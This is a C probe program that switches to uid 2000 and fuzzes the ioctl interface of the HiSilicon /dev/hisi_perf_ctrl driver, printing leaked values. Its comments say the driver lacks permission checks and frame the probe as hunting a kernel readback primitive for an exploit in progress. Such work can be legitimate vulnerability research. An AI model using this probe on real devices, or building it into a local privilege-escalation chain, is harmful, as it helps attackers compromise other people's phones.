/* Is /dev/hisi_perf_ctrl reachable at uid 2000, and does it leak anything?
 *
 * drivers/hisi/perf_ctrl/perf_ctrl.c implements a large ioctl surface with NO
 * permission checks at all (no capable(), no uid test).  Several commands are
 * pure "get_*" handlers that copy kernel values to user space:
 *     get_dev_cap, get_sched_stat, get_related_tid, get_ddr_flux, ...
 * A readback primitive is exactly what the exploit has been missing, so this is
 * worth probing even though the device normally looks like a vendor helper.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/stat.h>
#include <sys/sysmacros.h>
#include <unistd.h>

/* From include/linux/sched_perf_ctrl.h: PERF_CTRL_MAGIC and the command list.
 * We only need the type ('P') to build commands; _IOC_NR selects the handler. */
#define PERF_CTRL_MAGIC 'P'

static void show(const char *path)
{
    struct stat st;
    if (stat(path, &st) != 0) { printf("[pc] stat %s: %s\n", path, strerror(errno)); return; }
    printf("[pc] %s mode=%o major=%u minor=%u\n", path, st.st_mode & 07777,
           (unsigned)major(st.st_rdev), (unsigned)minor(st.st_rdev));
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[pc] uid before=%d\n", getuid());
    if (setgid(2000) || setuid(2000)) { printf("[pc] setuid failed\n"); return 1; }
    printf("[pc] uid after=%d\n", getuid());

    show("/dev/hisi_perf_ctrl");

    int fd = open("/dev/hisi_perf_ctrl", O_RDWR);
    printf("[pc] open(O_RDWR) = %d (%s)\n", fd, fd < 0 ? strerror(errno) : "OK");
    if (fd < 0) {
        fd = open("/dev/hisi_perf_ctrl", O_RDONLY);
        printf("[pc] open(O_RDONLY) = %d (%s)\n", fd, fd < 0 ? strerror(errno) : "OK");
        if (fd < 0) return 1;
    }

    /* try the pure-get handlers: NR 0..31, all with the right magic */
    for (int nr = 0; nr < 32; nr++) {
        unsigned long cmd = _IOC(_IOC_NONE, PERF_CTRL_MAGIC, nr, 8);
        unsigned long buf[8];
        memset(buf, 0xcc, sizeof buf);
        errno = 0;
        long r = ioctl(fd, cmd, buf);
        printf("[pc] nr=%-2d cmd=%#lx -> %ld errno=%d (%s)  data=", nr, cmd, r, errno, strerror(errno));
        for (int i = 0; i < 4; i++) printf("%016lx ", buf[i]);
        printf("\n");
        fflush(stdout);
    }
    close(fd);
    return 0;
}
